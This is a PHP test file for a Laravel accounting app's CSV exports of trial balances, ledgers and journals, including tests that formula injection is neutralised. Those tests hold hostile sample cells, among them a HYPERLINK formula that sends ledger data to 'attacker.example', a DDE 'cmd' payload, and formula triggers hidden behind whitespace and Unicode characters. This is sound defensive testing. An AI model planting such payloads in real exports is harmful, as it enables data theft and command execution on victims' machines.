<?php

use App\Models\Account;
use App\Models\User;
use App\Support\Csv;
use Illuminate\Support\Facades\DB;
use Symfony\Component\HttpFoundation\Response;

/**
 * Drain a streamed response. Returns the body exactly as sent, byte order
 * mark included — assertions about the BOM are the point of some tests.
 */
function csv_raw(Response $response): string
{
    ob_start();

    try {
        $response->sendContent();
    } finally {
        // Pop the buffer even if sendContent() throws, or every later write
        // in the process (including PHPUnit's own failure output) is captured
        // into a buffer nobody reads.
        $body = (string) ob_get_clean();
    }

    return $body;
}

function csv_body(Response $response): string
{
    return str_replace("\xEF\xBB\xBF", '', csv_raw($response));
}

/**
 * Parse the body into records so assertions survive fields that legitimately
 * contain commas or newlines.
 *
 * @return list<list<string>>
 */
function csv_records(Response $response): array
{
    $handle = fopen('php://memory', 'r+');
    fwrite($handle, csv_body($response));
    rewind($handle);

    $records = [];

    while (($record = fgetcsv($handle, 0, ',', '"', '')) !== false) {
        $records[] = $record;
    }

    fclose($handle);

    return $records;
}

beforeEach(function () {
    $this->user = User::factory()->create();
    $this->fundCluster = report_fundCluster();
    $this->cash = report_account('10101010');
    $this->income = report_account('40202010', ['account_group' => 'income', 'normal_balance' => 'credit']);
});

it('redirects guests away from the csv exports', function () {
    $this->get('/reports/trial-balance/csv')->assertRedirect('/login');
    $this->get('/reports/general-ledger/csv')->assertRedirect('/login');
    $this->get('/reports/journals/csv')->assertRedirect('/login');
});

it('exports the trial balance as csv with a labelled totals row', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '1500.00'],
        ['account_id' => $this->income->id, 'credit' => '1500.00'],
    ], '2026-07-10');

    $response = $this->actingAs($this->user)->get(
        "/reports/trial-balance/csv?fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    );

    $response->assertOk();
    $response->assertHeader('content-type', 'text/csv; charset=UTF-8');

    $records = csv_records($response->baseResponse);

    expect($records[0])->toBe(['Row Type', 'Account Code', 'Account Title', 'Debit', 'Credit']);
    expect($records[1])->toBe(['detail', '10101010', 'Account 10101010', '1500.00', '0.00']);
    expect(end($records))->toBe(['total', '', 'TOTAL', '1500.00', '1500.00']);
});

it('labels totals so summing the amount column does not double count', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '1500.00'],
        ['account_id' => $this->income->id, 'credit' => '1500.00'],
    ], '2026-07-10');

    $records = csv_records($this->actingAs($this->user)->get(
        "/reports/trial-balance/csv?fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    )->baseResponse);

    $detail = array_filter(array_slice($records, 1), fn (array $r): bool => $r[0] === 'detail');
    $summed = array_sum(array_map(fn (array $r): float => (float) $r[3], $detail));

    // Filtering to detail rows reproduces the reported total exactly; summing
    // the whole column would return twice this.
    expect($summed)->toBe(1500.00);
});

it('exports the general ledger as csv with labelled balance rows', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '900.00'],
        ['account_id' => $this->income->id, 'credit' => '900.00'],
    ], '2026-07-15');

    $response = $this->actingAs($this->user)->get(
        "/reports/general-ledger/csv?account_id={$this->cash->id}&fund_cluster_id={$this->fundCluster->id}&date_from=2026-07-01&date_to=2026-07-31"
    );

    $response->assertOk();

    $records = csv_records($response->baseResponse);

    expect($records[0])->toBe(['Row Type', 'Date', 'JEV No.', 'Particulars', 'Debit', 'Credit', 'Balance']);
    // Pin the values beside the labels, not just the labels themselves —
    // the controller emits those labels unconditionally.
    expect($records[1])->toBe(['beginning', '', '', 'Beginning balance', '', '', '0.00']);
    expect($records[2][0])->toBe('detail');
    expect($records[2][4])->toBe('900.00');
    expect($records[2][6])->toBe('900.00');
    expect(end($records))->toBe(['ending', '', '', 'Ending balance', '', '', '900.00']);
});

it('refuses to export a general ledger without an account', function () {
    // Without this guard the export returns 200 and a well-formed ledger of
    // zeros, which reads as a statement that the account had no activity.
    $this->actingAs($this->user)
        ->get("/reports/general-ledger/csv?fund_cluster_id={$this->fundCluster->id}&date_from=2026-07-01&date_to=2026-07-31")
        ->assertNotFound();
});

it('exports a journal as csv with one record per line', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '250.00'],
        ['account_id' => $this->income->id, 'credit' => '250.00'],
    ], '2026-07-20');

    $records = csv_records($this->actingAs($this->user)->get(
        "/reports/journals/csv?journal_type=GJ&fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    )->baseResponse);

    // Header, both sides of the entry, then the total.
    expect($records)->toHaveCount(4);
    expect($records[1][0])->toBe('detail');
    expect($records[1][4])->toBe('10101010');
    expect($records[2][4])->toBe('40202010');
    expect(end($records)[0])->toBe('total');
});

it('keeps a particulars field containing a comma in one column', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '10.00'],
        ['account_id' => $this->income->id, 'credit' => '10.00'],
    ], '2026-07-21', 'GJ', 'posted', 'Supplies, equipment, and freight');

    $records = csv_records($this->actingAs($this->user)->get(
        "/reports/journals/csv?journal_type=GJ&fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    )->baseResponse);

    expect($records[1][3])->toBe('Supplies, equipment, and freight');
});

it('neutralises spreadsheet formulas in free-text fields', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '10.00'],
        ['account_id' => $this->income->id, 'credit' => '10.00'],
    ], '2026-07-22', 'GJ', 'posted', '=HYPERLINK("https://attacker.example/?d="&A1,"Total")');

    $records = csv_records($this->actingAs($this->user)->get(
        "/reports/journals/csv?journal_type=GJ&fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    )->baseResponse);

    // Leading apostrophe makes the spreadsheet treat it as text, not a live
    // formula that would exfiltrate the surrounding ledger on open.
    expect($records[1][3])->toBe('\'=HYPERLINK("https://attacker.example/?d="&A1,"Total")');
});

it('leaves numeric amounts alone when neutralising formulas', function () {
    // A negative amount starts with "-" but is not a formula. Prefixing it
    // would turn every credit balance into text and break the arithmetic the
    // export exists to support.
    $rows = [['detail', '-1500.00', '+250.00', '=BAD()', '-not a number']];

    $response = Csv::download('probe.csv', ['a', 'b', 'c', 'd', 'e'], $rows);
    $records = csv_records($response);

    expect($records[1])->toBe(['detail', '-1500.00', '+250.00', '\'=BAD()', '\'-not a number']);
});

it('writes a utf-8 byte order mark so excel reads non-ascii correctly', function () {
    report_jev($this->fundCluster, $this->user, [
        ['account_id' => $this->cash->id, 'debit' => '10.00'],
        ['account_id' => $this->income->id, 'credit' => '10.00'],
    ], '2026-07-23');

    $raw = csv_raw($this->actingAs($this->user)->get(
        "/reports/journals/csv?journal_type=GJ&fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    )->baseResponse);

    expect(str_starts_with($raw, "\xEF\xBB\xBF"))->toBeTrue();
});

it('names the download after the report and period', function () {
    $response = $this->actingAs($this->user)->get(
        "/reports/trial-balance/csv?fund_cluster_id={$this->fundCluster->id}&year=2026&month=7"
    );

    // The filename is the only place the export records what it is.
    expect($response->headers->get('content-disposition'))
        ->toContain('trial-balance-01-2026-07.csv');
});

it('does not read the whole chart of accounts to export one ledger', function () {
    // resolveFilters loads every account to populate the picker on the index
    // page. print and csv need one account, so they use resolveContext — a
    // full-table read per export would otherwise scale with the chart of
    // accounts, which is over a thousand rows for a complete Philippine RCA.
    foreach (range(1, 25) as $n) {
        report_account(sprintf('9%07d', $n));
    }

    $unfiltered = [];
    DB::listen(function ($query) use (&$unfiltered) {
        if (str_contains($query->sql, 'from "accounts"') && ! str_contains($query->sql, 'where')) {
            $unfiltered[] = $query->sql;
        }
    });

    $this->actingAs($this->user)->get(
        "/reports/general-ledger/csv?account_id={$this->cash->id}&fund_cluster_id={$this->fundCluster->id}&date_from=2026-07-01&date_to=2026-07-31"
    )->assertOk();

    expect($unfiltered)->toBe([]);
});

it('neutralises formulas hidden behind leading whitespace', function () {
    // The guard originally inspected $value[0], so " =SUM(A1)" slipped past.
    // Whether a spreadsheet trims that before deciding the cell is a formula
    // varies by application, so whitespace must not be a way around it.
    $rows = [[' =SUM(A1)', "\t=cmd|'/c calc'!A0", '   +HYPERLINK("http://x")', '  plain text', '   ']];

    $records = csv_records(Csv::download('probe.csv', ['a', 'b', 'c', 'd', 'e'], $rows));

    expect($records[1][0])->toBe("' =SUM(A1)");
    expect($records[1][1])->toBe("'\t=cmd|'/c calc'!A0");
    expect($records[1][2])->toBe('\'   +HYPERLINK("http://x")');
    expect($records[1][3])->toBe('  plain text');
    expect($records[1][4])->toBe('   ');
});

it('refuses a ledger export when no active fund cluster exists', function () {
    // beforeEach seeds one active cluster; deactivate it so resolveContext
    // has nothing to fall back to and $fundCluster resolves to null. Without
    // the guard the export returns 200 and a zero ledger under a
    // legitimate-looking filename.
    $this->fundCluster->update(['is_active' => false]);

    $this->actingAs($this->user)
        ->get("/reports/general-ledger/csv?account_id={$this->cash->id}&date_from=2026-07-01&date_to=2026-07-31")
        ->assertNotFound();
});

it('neutralises formulas behind unicode whitespace and control characters', function () {
    // ltrim()'s default charlist is ASCII only, so a non-breaking space or a
    // form feed ahead of the trigger would otherwise reach the spreadsheet.
    $rows = [["\u{00A0}=SUM(A1)", "\u{2007}+HYPERLINK(\"http://x\")", "\x0C=BAD()", "\u{200B}@SUM(A1)", "\u{00A0}plain"]];

    $records = csv_records(Csv::download('probe.csv', ['a', 'b', 'c', 'd', 'e'], $rows));

    expect($records[1][0])->toBe("'\u{00A0}=SUM(A1)");
    expect($records[1][1])->toBe("'\u{2007}+HYPERLINK(\"http://x\")");
    expect($records[1][2])->toBe("'\x0C=BAD()");
    expect($records[1][3])->toBe("'\u{200B}@SUM(A1)");
    expect($records[1][4])->toBe("\u{00A0}plain");
});

it('refuses trial-balance and journal exports when no active fund cluster exists', function () {
    // Same reasoning as the ledger export: a zero report under a legitimate
    // filename reads as a real statement rather than an absence of context.
    $this->fundCluster->update(['is_active' => false]);

    $this->actingAs($this->user)
        ->get('/reports/trial-balance/csv?year=2026&month=7')
        ->assertNotFound();

    $this->actingAs($this->user)
        ->get('/reports/journals/csv?journal_type=GJ&year=2026&month=7')
        ->assertNotFound();
});
